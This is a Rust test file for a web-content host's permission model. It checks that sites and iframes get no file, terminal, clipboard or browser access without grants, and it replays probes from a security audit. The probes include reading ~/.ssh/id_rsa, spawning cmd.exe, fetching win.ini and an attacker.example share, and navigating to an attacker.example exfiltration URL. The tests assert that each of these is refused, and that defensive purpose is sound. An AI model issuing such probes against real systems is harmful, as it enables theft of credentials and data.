//! The trust model (`grants.rs`), end to end through `Scripts` and the host's operations, as the JS bridge asks them:
//! a site opened from a folder of this computer gets no files, programs, clipboard or opener unless the host granted
//! them; an iframe's world (srcdoc, sandbox or not) gets nothing from its page; the content's bytecode is not given
//! unless trusted. Each test replays a probe of the security audit of 2026-11-25 (C1, C3, E1, E2, F1 and the fetch of
//! any `file:` address). Needs Windows' fonts (skipped elsewhere).

use std::cell::RefCell;
use std::rc::Rc;

use lilyframe_host::draw::{DrawList, Rect};
use lilyframe_host::grants::Grants;
use lilyframe_host::scripts::{JsWorld, KeyInput, Scripts, clipboard_permitted, host_op};
use lilyframe_host::scrollbar::Textures;
use lilyframe_host::view::{Glyph, Host, ImageTexture, ViewOptions};

#[derive(Default)]
struct FakeHost;

impl Textures for FakeHost {
    fn texture(&mut self, _: &str, _: u32, _: u32, make: &mut dyn FnMut() -> Vec<u8>) -> u32 {
        make();
        1
    }
}

impl Host for FakeHost {
    fn glyph(&mut self, _: &str, _: f32, codepoint: u32) -> Option<Glyph> {
        (codepoint != ' ' as u32).then_some(Glyph { texture: 7, width: 8.0, height: 11.0, bearing_x: 0.0, bearing_y: 11.0, uv: Rect::new(0.0, 0.0, 1.0, 1.0) })
    }
    fn image(&mut self, _: &str, _: Option<(f32, f32, f32)>, _: (f32, f32)) -> Option<ImageTexture> {
        None
    }
    fn image_size(&self, _: &str) -> Option<(u32, u32)> {
        None
    }
    fn has_image(&self, _: &str) -> bool {
        false
    }
    fn is_svg(&self, _: &str) -> bool {
        false
    }
    fn clipboard_set(&mut self, _: &str) {}
    fn clipboard_get(&mut self) -> Option<String> {
        None
    }
}

/// What a page's script would ask of the host, asked by this world when the host calls it: each `(op, arg)` of
/// `probes` asked during `__lily_run` (the page's first scripts), and during each `__lily_event` whether the clipboard
/// may be read now; the answers kept.
#[derive(Default, Clone)]
struct Probe {
    asked: Rc<RefCell<Vec<(String, Option<String>)>>>,
    probes: Vec<(String, String)>,
    bytecode: Rc<RefCell<usize>>,
    clipboard_during_event: Rc<RefCell<Vec<bool>>>,
}

impl JsWorld for Probe {
    fn call(&mut self, name: &str, arg: &str) -> Result<String, String> {
        match name {
            "__lily_run" => {
                for (op, a) in &self.probes {
                    self.asked.borrow_mut().push((op.clone(), host_op(op, a)));
                }
            }
            "__lily_event" => self.clipboard_during_event.borrow_mut().push(clipboard_permitted("clipboard.read")),
            n if n.starts_with("host.") => {
                let answer = host_op(&n[5..], arg);
                self.asked.borrow_mut().push((n[5..].to_string(), answer));
            }
            _ => {}
        }
        Ok(if name == "__lily_mutations" { "[]".into() } else { String::new() })
    }
    fn run_jobs(&mut self) -> Result<(), String> {
        Ok(())
    }
    fn load_bytecode(&mut self, _: &[u8]) -> bool {
        *self.bytecode.borrow_mut() += 1;
        true
    }
}

fn fonts() -> bool {
    std::path::Path::new("C:/Windows/Fonts/arial.ttf").exists()
}

fn site(name: &str, page: &str) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("lilyframe-host-trust-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("index.html"), page).unwrap();
    std::fs::write(dir.join("data.json"), "{\"site\":true}").unwrap();
    dir
}

fn draw(view: &mut lilyframe_host::view::View) {
    let mut list = DrawList::new();
    view.frame(&mut FakeHost, &mut list, Rect::new(0.0, 0.0, 400.0, 300.0), 1.0).expect("a frame");
}

const PAGE: &str = "<!doctype html><html><body><p>page</p><script>1</script></body></html>";

/// The audit's C1 probe: what a site's scripts would call to read the user's key and start a program.
fn c1_probes() -> Vec<(String, String)> {
    let home = std::env::var("USERPROFILE").unwrap_or_else(|_| "C:/Users/Default".into());
    vec![
        ("fs.available".into(), String::new()),
        ("fs.read".into(), format!("{home}/.ssh/id_rsa")),
        ("fs.home".into(), String::new()),
        ("pty.available".into(), String::new()),
        ("pty.env".into(), String::new()),
        ("pty.spawn".into(), r#"{"file":"C:\\Windows\\System32\\cmd.exe","args":["/c","echo pwned"]}"#.into()),
    ]
}

/// C1: a site opened from a folder (`--site`, what a received zip or a cloned repository is) without a grant: no file
/// operation, no program, nothing answered at all.
#[test]
fn a_site_from_a_folder_gets_no_files_and_no_programs_without_a_grant() {
    if !fonts() {
        return;
    }
    let dir = site("c1", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes: c1_probes(), ..Probe::default() };
    let _scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    for (op, answer) in world.asked.borrow().iter() {
        assert_eq!(answer, &None, "{op} answered without a grant");
    }
    assert_eq!(world.asked.borrow().len(), 6);
    let _ = std::fs::remove_dir_all(&dir);
}

/// C1 with the grant: `fs` for one folder answers in it, and refuses outside it (`..`, another folder); `pty` granted
/// apart.
#[test]
fn a_granted_site_works_in_its_folders_only() {
    if !fonts() {
        return;
    }
    let dir = site("granted", PAGE);
    let data = dir.join("data");
    std::fs::create_dir_all(&data).unwrap();
    std::fs::write(data.join("mine.txt"), "mine").unwrap();
    let grants = Grants::parse_option(&format!("fs={}", data.display())).unwrap();
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let probes = vec![
        ("fs.available".into(), String::new()),
        ("fs.read".into(), data.join("mine.txt").to_string_lossy().into_owned()),
        ("fs.read".into(), format!("{}/../index.html", data.display())),
        ("fs.read".into(), "C:/Windows/win.ini".into()),
        ("pty.available".into(), String::new()),
    ];
    let mut world = Probe { probes, ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants);
    let asked = world.asked.borrow();
    assert_eq!(asked[0].1.as_deref(), Some("1"));
    assert!(asked[1].1.as_deref().is_some_and(|a| a.contains("\"b\"")), "{:?}", asked[1]);
    assert_eq!(asked[2].1.as_deref(), Some("{\"e\":\"EACCES\"}"), "the site's page, above the folder granted");
    assert_eq!(asked[3].1.as_deref(), Some("{\"e\":\"EACCES\"}"));
    assert_eq!(asked[4].1, None, "pty not granted");
    let _ = std::fs::remove_dir_all(&dir);
}

/// The fetch of any `file:` address (the window chrome's audit): without `fs`, a page reads its site's files and no
/// other (`file:///C:/Windows/win.ini` is not found); with `fs`, its folders too.
#[test]
fn a_page_fetches_its_sites_files_and_nothing_else() {
    if !fonts() {
        return;
    }
    let dir = site("fetch", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe::default();
    let mut scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    let own = format!("file:///{}", dir.join("data.json").to_string_lossy().replace('\\', "/"));
    for (url, found) in [
        (own.as_str(), true),
        ("file:///C:/Windows/win.ini", false),
        ("file://attacker.example/share/x", false),
    ] {
        scripts.call_function(&mut world, &mut opened.view, "host.fetch", &format!("{{\"url\":{}}}", lilyframe_host::json::quote(url)));
        let answer = world.asked.borrow().last().unwrap().1.clone().unwrap_or_default();
        assert_eq!(answer.contains("\"status\":200"), found, "{url}: {answer}");
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// E2 and F1: no clipboard read and no address handed to the system without the user. A page's script reads the
/// clipboard only with `clipboard-read` during a gesture; the user's own Ctrl+V gives it during that key only. A
/// navigation to the web without a gesture opens nothing (`open-external` lets it).
#[test]
fn the_clipboard_and_the_systems_browser_wait_for_the_user() {
    if !fonts() {
        return;
    }
    let dir = site("clipboard", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe::default();
    let mut scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    // (The process's gesture is shared by the tests of this file: none yet unless a key below gave it.)
    let exfiltrate = r#"{"url":"https://attacker.example/c?d=CLIPBOARD-CANARY"}"#;
    scripts.call_function(&mut world, &mut opened.view, "host.navigate", exfiltrate);
    // (The gesture is the page's own: another test's keys do not count.)
    assert!(scripts.take_opened().is_empty(), "a navigation without a gesture opened the browser");
    assert_eq!(scripts.take_navigation(), None, "a web address never replaces the page");
    // Outside a call, and with no grant: never.
    assert!(!clipboard_permitted("clipboard.read"));
    // The user's Ctrl+V: during that key only.
    fn key(k: &str, mods: i32) -> KeyInput<'_> {
        KeyInput { kind: "keydown", key: k, code: "KeyV", key_code: 86, repeat: false, mods }
    }
    scripts.key_event(&mut world, &mut opened.view, &key("v", 2));
    scripts.key_event(&mut world, &mut opened.view, &key("a", 0));
    assert_eq!(*world.clipboard_during_event.borrow(), [true, false], "Ctrl+V gives the clipboard, a plain key does not");
    // A gesture now (the keys above): without the capability, a script still reads nothing.
    scripts.call_function(&mut world, &mut opened.view, "host.fetch", "{}");
    assert!(!clipboard_permitted("clipboard.read"));
    // With the gesture, the navigation opens (once, to the system's browser).
    scripts.call_function(&mut world, &mut opened.view, "host.navigate", exfiltrate);
    assert_eq!(scripts.take_opened(), ["https://attacker.example/c?d=CLIPBOARD-CANARY"]);
    // Never a program or a file, gesture or not.
    for url in ["file:///C:/Windows/System32/calc.exe", "ms-settings:privacy", "javascript:alert(1)"] {
        scripts.call_function(&mut world, &mut opened.view, "host.open", &format!("{{\"url\":{}}}", lilyframe_host::json::quote(url)));
    }
    assert!(scripts.take_opened().is_empty());
    let _ = std::fs::remove_dir_all(&dir);
}

/// E1: the bundle's bytecode is given to the world only when the host trusts it (`trusted-bytecode`): its sources run.
#[test]
fn the_contents_bytecode_is_not_run_unless_trusted() {
    if !fonts() {
        return;
    }
    let dir = site("bytecode", PAGE);
    let code = vec![lilyframe_host::bytecode::Bytecode { source_hash: 1, flags: 0, quickjs: "0.18.0".into(), envelope: vec![0u8; 64] }];
    for (grants, given) in [(Grants::none(), 0), (Grants::parse_option("trusted-bytecode").unwrap(), 1)] {
        let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
        draw(&mut opened.view);
        let dom = opened.dom.take().unwrap();
        let mut world = Probe::default();
        let s = Scripts::start_granted(&mut world, &mut opened.view, &dom, &code, (400.0, 300.0), opened.live.take(), "", grants);
        assert_eq!((s.bytecode_given, *world.bytecode.borrow()), (given, given as usize));
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// C3: an iframe's page (srcdoc, sandbox="allow-scripts" or not) runs in a world of its own with nothing granted,
/// though its page has `fs` and `pty`; a sandbox without allow-scripts runs no script at all.
#[test]
fn an_iframes_world_inherits_nothing() {
    if !fonts() {
        return;
    }
    let page = "<!doctype html><html><body>\
        <iframe id=a srcdoc=\"<p>a</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <iframe id=b sandbox=allow-scripts srcdoc=\"<p>b</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <iframe id=c sandbox srcdoc=\"<p>c</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <script>1</script></body></html>";
    let dir = site("frames", page);
    let grants = Grants::parse_option(&format!("fs={},pty,clipboard-read,trusted-bytecode,open-external", dir.display())).unwrap();
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    let frames = Probe { probes: c1_probes(), ..Probe::default() };
    let started = Rc::new(RefCell::new(0usize));
    {
        let (frames, started) = (frames.clone(), started.clone());
        opened.view.worlds = Some(Rc::new(move || {
            *started.borrow_mut() += 1;
            Some(Box::new(frames.clone()) as Box<dyn JsWorld>)
        }));
    }
    opened.view.frame_site = Some(lilyframe_host::frames::FrameSite { root: dir.to_string_lossy().into_owned(), directory: dir.to_string_lossy().into_owned() });
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes: vec![("fs.available".into(), String::new())], ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants);
    assert_eq!(world.asked.borrow()[0].1.as_deref(), Some("1"), "the page itself has fs");
    for _ in 0..3 {
        draw(&mut opened.view);
    }
    assert_eq!(*started.borrow(), 2, "a world for the srcdoc and the allow-scripts sandbox, none for the bare sandbox");
    let asked = frames.asked.borrow();
    assert_eq!(asked.len(), 12, "{asked:?}");
    for (op, answer) in asked.iter() {
        assert_eq!(answer, &None, "an iframe's {op} answered");
    }
    let _ = std::fs::remove_dir_all(&dir);
}
